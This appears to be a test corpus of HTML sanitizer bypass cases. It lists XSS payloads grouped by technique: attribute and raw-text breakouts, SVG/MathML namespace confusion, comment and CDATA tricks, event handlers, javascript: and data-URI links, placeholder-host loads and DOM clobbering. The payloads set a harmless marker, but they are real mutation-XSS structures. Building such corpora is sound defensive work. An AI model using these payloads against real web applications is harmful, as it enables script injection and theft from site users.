# HTML sanitizer cases

<div><strong>Corpus preview</strong></div>

## Attribute breakouts

<div><p title="</p><img src=x onerror=window.__xss=1>">Attribute breakout paragraph</p></div>

<div><abbr title="&quot;><img src=x onerror=window.__xss=1>">Entity quote breakout</abbr></div>

<div><span title='&#39; onmouseover=window.__xss=1 x=&#39;'>Entity apostrophe breakout</span></div>

<div><span title="]]><img src=x onerror=window.__xss=1>">CDATA close in an attribute</span></div>

<div><a title="<!--"><img title="--><img src=x onerror=window.__xss=1>"></a>Comment inside attributes</div>

<div><img/src=x/onerror=window.__xss=1>Slash-separated attributes</div>

## Raw-text breakouts

<div><noscript><p title="</noscript><img src=x onerror=window.__xss=1>"></p></noscript></div>

<div><noembed><p title="</noembed><img src=x onerror=window.__xss=1>"></p></noembed></div>

<div><noframes><p title="</noframes><img src=x onerror=window.__xss=1>"></p></noframes></div>

<div><xmp><p title="</xmp><img src=x onerror=window.__xss=1>"></p></xmp></div>

<div><iframe><p title="</iframe><img src=x onerror=window.__xss=1>"></p></iframe></div>

<div><textarea><p title="</textarea><img src=x onerror=window.__xss=1>"></p></textarea></div>

<div><title><p title="</title><img src=x onerror=window.__xss=1>"></p></title></div>

<div><style><p title="</style><img src=x onerror=window.__xss=1>"></p></style></div>

<div><noscript><noscript></noscript><img src=x onerror=window.__xss=1></noscript></div>

<div><plaintext><img src=x onerror=window.__xss=1></div>

## Templates and declarative shadow DOM

<div><template><img src=x onerror=window.__xss=1></template></div>

<div><template><template><img src=x onerror=window.__xss=1></template></template></div>

<div><template><style></template><img src=x onerror=window.__xss=1></style></template></div>

<div><div><template shadowrootmode=open><img src=x onerror=window.__xss=1></template>Open shadow host</div></div>

<div><div><template shadowrootmode=closed><style>@import url(https://xss.invalid/dompurify-shadow-import);</style><slot></slot></template>Closed shadow host</div></div>

## Comment, processing-instruction and CDATA breakouts

<!--><img src=x onerror=window.__xss=1>

<div><!--><img src=x onerror=window.__xss=1></div>

<div><!---><img src=x onerror=window.__xss=1></div>

<div><!-- x --!><img src=x onerror=window.__xss=1></div>

<div><?x><img src=x onerror=window.__xss=1></div>

<div><?xml version="1.0"?><img src=x onerror=window.__xss=1></div>

<div><![CDATA[><img src=x onerror=window.__xss=1>]]></div>

<div><svg><![CDATA[><img src=x onerror=window.__xss=1>]]></svg></div>

<div><math><![CDATA[</math><img src=x onerror=window.__xss=1>]]></math></div>

<div><svg><!--</svg><img src=x onerror=window.__xss=1>--></svg></div>

<div><svg><style><!--</style><img src=x onerror=window.__xss=1>--></style></svg></div>

## Namespace confusion

<div><svg></p><style><a id="</style><img src=x onerror=window.__xss=1>"></svg></div>

<div><svg><p><style><img title="</style><img src=x onerror=window.__xss=1>"></style></p></svg></div>

<div><math><mtext><table><mglyph><style><img title="</style><img src=x onerror=window.__xss=1>"></style></mglyph></table></mtext></math></div>

<div><form><math><mtext></form><form><mglyph><style></math><img src=x onerror=window.__xss=1></style></mglyph></form></mtext></math></div>

<div><math><mtext><table><mglyph><svg><mtext><style><path id="</style><img src=x onerror=window.__xss=1>"></style></mtext></svg></mglyph></table></mtext></math></div>

<div><math><mtext><mglyph><svg><mtext><textarea><a title="</textarea><img src=x onerror=window.__xss=1>"></textarea></mtext></svg></mglyph></mtext></math></div>

<div><math><mtext><malignmark><style><img title="</style><img src=x onerror=window.__xss=1>"></style></malignmark></mtext></math></div>

<div><select><selectedcontent><img src=x onerror=window.__xss=1></selectedcontent></select></div>

<div><select><style><img title="</style><img src=x onerror=window.__xss=1>"></style></select></div>

<div><math><annotation-xml encoding="text/html"><style><img title="</style><img src=x onerror=window.__xss=1>"></style></annotation-xml></math></div>

<div><math><annotation-xml encoding="text/html"><img src=x onerror=window.__xss=1></annotation-xml></math></div>

<div><svg><foreignObject><img src=x onerror=window.__xss=1></foreignObject></svg></div>

<div><svg><foreignObject><math><mtext><style><img title="</style><img src=x onerror=window.__xss=1>"></style></mtext></math></foreignObject></svg></div>

<div><svg><desc><style><img title="</style><img src=x onerror=window.__xss=1>"></style></desc></svg></div>

<div><svg><title><style><img title="</style><img src=x onerror=window.__xss=1>"></style></title></svg></div>

<div><svg><style><img src=x onerror=window.__xss=1></style></svg></div>

<div><math><mi><style><img title="</style><img src=x onerror=window.__xss=1>"></style></mi></math></div>

<div><svg><foreignObject><table><tr><td><img src=x onerror=window.__xss=1></td></tr></table></foreignObject></svg></div>

## Deep nesting

<div>{{nest 300 div}}<img src=x onerror=window.__xss=1>{{/nest}}</div>

<div>{{nest 510 div}}<svg><p><style><img title="</style><img src=x onerror=window.__xss=1>"></style></p></svg>{{/nest}}</div>

<div>{{nest 40 span}}<img src=x onerror=window.__xss=1>{{/nest}}</div>

<div>{{nest 200 b}}<math><mtext><table><mglyph><style><img title="</style><img src=x onerror=window.__xss=1>"></style></mglyph></table></mtext></math>{{/nest}}</div>

## Event handlers

<div onclick=window.__xss=1>Lowercase click handler</div>

<div ONCLICK=window.__xss=1>Uppercase click handler</div>

<div OnClick=window.__xss=1>Mixed case click handler</div>

<div oNcLiCk=window.__xss=1>Alternating case click handler</div>

<div><img src=x onerror=window.__xss=1 alt="Lowercase error handler"></div>

<div><img src=x ONERROR=window.__xss=1 alt="Uppercase error handler"></div>

<div><img src=x OnErRoR=window.__xss=1 alt="Mixed case error handler"></div>

<div><image src=x onerror=window.__xss=1 alt="Image renamed to img"></div>

<div><details open ontoggle=window.__xss=1><summary>Toggle handler</summary>Details body</details></div>

<div><details OnToGgLe=window.__xss=1 open><summary>Mixed case toggle handler</summary></details></div>

<div><svg onload=window.__xss=1><text>SVG load handler</text></svg></div>

<div><svg><animate onbegin=window.__xss=1 attributeName=x dur=1s></animate></svg></div>

<div><svg><set onbegin=window.__xss=1 attributeName=x to=1></set></svg></div>

<div><video><source onerror=window.__xss=1></video></div>

<div><video src=x onerror=window.__xss=1></video></div>

<div><audio src=x onerror=window.__xss=1></audio></div>

<div><input autofocus onfocus=window.__xss=1></div>

<div><custom-element onclick=window.__xss=1>Custom element handler</custom-element></div>

<div><span is=x-foo onmouseover=window.__xss=1>Customized built-in handler</span></div>

<div><body onload=window.__xss=1 onpageshow=window.__xss=1>Body attribute merge</div>

<div><math onmouseover=window.__xss=1><mtext>MathML handler</mtext></math></div>

<div><marquee onstart=window.__xss=1>Marquee start handler</marquee></div>

<div><picture><source srcset=x onerror=window.__xss=1><img src=x alt="Picture source handler"></picture></div>

## Navigation and loading

<div><iframe srcdoc="<script>parent.__xss=1</script>"></iframe></div>

<div><iframe src="javascript:window.__xss=1"></iframe></div>

<div><meta http-equiv="refresh" content="0;url=javascript:window.__xss=1"></div>

<div><meta http-equiv="refresh" content="0;url=https://xss.invalid/dompurify-meta-refresh"></div>

<div><object data="https://xss.invalid/dompurify-object"></object></div>

<div><object data="javascript:window.__xss=1"></object></div>

<div><embed src="https://xss.invalid/dompurify-embed"></div>

<div><embed src="javascript:window.__xss=1"></div>

<div><link rel="stylesheet" href="https://xss.invalid/dompurify-link-stylesheet"></div>

<div><link rel="import" href="https://xss.invalid/dompurify-link-import"></div>

<div><style>@import url(https://xss.invalid/dompurify-style-import);</style></div>

<div><style>div{background:url(https://xss.invalid/dompurify-style-url)}</style></div>

<div><svg><use href="https://xss.invalid/dompurify-use#x"></use></svg></div>

<div><svg><use xlink:href="data:image/svg+xml,%3Csvg%20id=%22x%22%20xmlns=%22http://www.w3.org/2000/svg%22%20onload=%22window.__xss=1%22/%3E#x"></use></svg></div>

<div><svg><image href="https://xss.invalid/dompurify-svg-image"></image></svg></div>

<div><svg><a><animate attributeName=href values=javascript:window.__xss=1 /><text x=20 y=20>Animated link</text></a></svg></div>

<div><svg><a><set attributeName=href to=javascript:window.__xss=1 /><text x=20 y=20>Set link</text></a></svg></div>

<div><svg><a xlink:href="javascript:window.__xss=1"><text x=20 y=20>XLink link</text></a></svg></div>

<div><math href="javascript:window.__xss=1"><mtext>Math link</mtext></math></div>

<div><math><mi xlink:href="javascript:window.__xss=1">Math token link</mi></math></div>

<div><a href="javascript:window.__xss=1">Script link</a></div>

<div><form><button formaction="javascript:window.__xss=1">Form action button</button></form></div>

<div><form action="javascript:window.__xss=1"><input type=submit value=Send></form></div>

<div><a href="ping.md" ping="https://xss.invalid/dompurify-ping">Ping link</a></div>

<div><a href=https://example.invalid ping=https://xss.invalid/ping-1>Ping link to another site</a></div>

<div><a href=https://example.invalid ping="https://xss.invalid/ping-2 https://xss.invalid/ping-3">Ping link with two addresses</a></div>

<div><map><area href=https://example.invalid ping=https://xss.invalid/ping-4 alt="Ping area"></map></div>

<div><img srcset="javascript:window.__xss=1" alt="Single script srcset candidate"></div>

<div><img srcset="x.png 1x, javascript:window.__xss=1 2x" alt="Second script srcset candidate"></div>

<div><img srcset="data:image/svg+xml,%3Csvg%20xmlns=%22http://www.w3.org/2000/svg%22%20onload=window.__xss=1%3E%3C/svg%3E 1x" alt="SVG data srcset candidate"></div>

<div><picture><source srcset="javascript:window.__xss=1"><img src=x alt="Single script picture source"></picture></div>

<div><picture><source srcset="x.png 1x, javascript:window.__xss=1 2x"><img src=x alt="Second script picture source"></picture></div>

<div><picture><source srcset="data:image/svg+xml,%3Csvg%20xmlns=%22http://www.w3.org/2000/svg%22%20onload=window.__xss=1%3E%3C/svg%3E 1x" type="image/svg+xml"><img src=x alt="SVG data picture source"></picture></div>

<div><script>window.__xss=1</script>Script element</div>

<div><script src="https://xss.invalid/dompurify-script-src"></script></div>

<div><svg><script>window.__xss=1</script></svg></div>

<div><svg><script href="https://xss.invalid/dompurify-svg-script"></script></svg></div>

## Window named access

<div><img name=__xss alt="Named image"></div>

<div><a id=__xss>Named anchor</a></div>

<div><form name=__xss>Named form</form></div>

<div><object id=__xss></object></div>

<div><embed name=__xss></div>

<div><iframe name=__xss></iframe></div>

<div><a id=rmdPwned>Named anchor for the second marker</a></div>

## Form clobbering

<div><form id="corpus-form"><input name="id"><img src=x onerror=window.__xss=1><span>Form id sibling</span></form></div>

<div><form><input name="children"><img src=x onerror=window.__xss=1><span>Form children sibling</span></form></div>

<div><form><input name="action"><img src=x onerror=window.__xss=1><span>Form action sibling</span></form></div>

<div><form><input name="elements"><img src=x onerror=window.__xss=1><span>Form elements sibling</span></form></div>

<div><form><input name="submit"><img src=x onerror=window.__xss=1><span>Form submit sibling</span></form></div>

<div><form><input name="method"><img src=x onerror=window.__xss=1><span>Form method sibling</span></form></div>

<div><form><input name="attributes"><img src=x onerror=window.__xss=1><span>Form attributes sibling</span></form></div>

<div><form><input name="nodeName"><img src=x onerror=window.__xss=1><span>Form nodeName sibling</span></form></div>

<div><form><input name="removeChild"><img src=x onerror=window.__xss=1><span>Form removeChild sibling</span></form></div>

<div><form><input name="parentNode"><img src=x onerror=window.__xss=1><span>Form parentNode sibling</span></form></div>
